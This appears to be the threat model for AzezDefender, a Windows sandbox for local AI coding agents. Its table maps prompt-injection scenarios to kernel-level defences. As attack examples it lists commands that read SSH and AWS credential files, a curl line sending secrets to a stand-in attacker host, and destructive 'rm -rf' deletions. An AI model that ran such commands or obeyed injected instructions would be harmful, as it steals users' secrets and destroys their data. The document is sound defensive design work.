# AzezDefender Security & Threat Model

AzezDefender is specifically engineered to neutralize threats posed by autonomous or prompt-injected AI agents running locally on Windows developer workstations.

## Threat Matrix

| Threat Vector | Attack Scenario | AzezDefender Defense Mechanism | Enforcement Layer |
| :--- | :--- | :--- | :--- |
| **Prompt Injection -> Credential Theft** | Malicious repo/webpage instructs agent to `cat ~/.ssh/id_rsa` or `~/.aws/credentials` | AppContainer SID has zero access to `%USERPROFILE%`; `USERPROFILE`/`APPDATA`/`LOCALAPPDATA` redirected to ephemeral VFS | **NT Kernel (AppContainer + NTFS)** |
| **Active Exfiltration Detection** | Compromised agent probes `.aws/credentials`, `.env.production`, `.ssh/id_rsa`, or Chrome Cookies | Canary Honeypot files planted inside ephemeral VFS; watcher immediately triggers `NtSuspendProcess` (freeze) or `TerminateJobObject` (kill) + red UI alert | **Honeypot IDS + NT Job Object** |
| **Data Exfiltration via Webhook** | Agent runs `curl https://attacker.evil/steal -d @secret` | **Air-Gapped mode** strips `WinCapabilityInternetClientSid` (kernel denies sockets with `WSAEACCES`); **Allowlist mode** installs AppContainer-scoped outbound firewall rules | **Win32 Capability SID + WFP/Firewall** |
| **Ransomware / Hallucinated `rm -rf`** | Agent deletes source files or corrupts codebase | **Shadow Mode (CoW)** isolates all writes inside `.azez/staging/<session_id>/`; 1-click **Discard & Rollback** leaves original repo untouched | **Copy-on-Write Staging** |
| **Sibling File Snooping** | Single-file agent tries to read `.env` in the same folder as `task.py` | **Single-File Lock** grants `FILE_TRAVERSE` only on parent directories—no `FILE_LIST_DIRECTORY`, no sibling file access | **NTFS DACL Engine** |
| **Clipboard / Password Scraping & UI Spoofing** | Agent reads copied passwords from Windows Clipboard or injects keystrokes into elevated terminals | Job Object `JOB_OBJECT_UILIMIT_READCLIPBOARD`, `WRITECLIPBOARD`, `HANDLES`, `DISPLAYSETTINGS`, `DESKTOP` + Low Integrity UIPI | **Win32k / Job Object UIPI** |
| **Memory Leak / Fork Bomb / Infinite Loop** | Agent spawns runaway build loops exhausting host RAM/CPU | `JOB_OBJECT_LIMIT_JOB_MEMORY`, `JOB_OBJECT_CPU_RATE_CONTROL_HARD_CAP`, `JOB_OBJECT_LIMIT_KILL_ON_JOB_CLOSE`, optional `CHILD_PROCESS_RESTRICTED` | **NT Kernel Job Object** |
| **Orphaned NTFS ACLs After Crash** | Host power loss leaves temporary AppContainer SIDs on user files | Atomic pre-write rollback journal (`%LOCALAPPDATA%\AzezDefender\journal.json`) + automatic self-healing on next launch or `azez cleanup` | **Transactional Journal** |

## Non-Goals / Known Boundaries

- AzezDefender relies on the Windows NT kernel's AppContainer security boundary. Kernel zero-days (ring-0 exploits) are outside user-mode sandbox scope.
- Windows Firewall rule creation (`netsh advfirewall`) in **AI API Allowlist** mode requires an elevated shell; when run as a standard user, AzezDefender degrades gracefully with a clear warning while keeping full AppContainer, DACL, Job Object, Honeypot, and `GetExtendedTcpTable` TCP telemetry active. Air-Gapped mode (`--net none`) requires **zero** admin privileges because it strips `INTERNET_CLIENT` at process creation time.
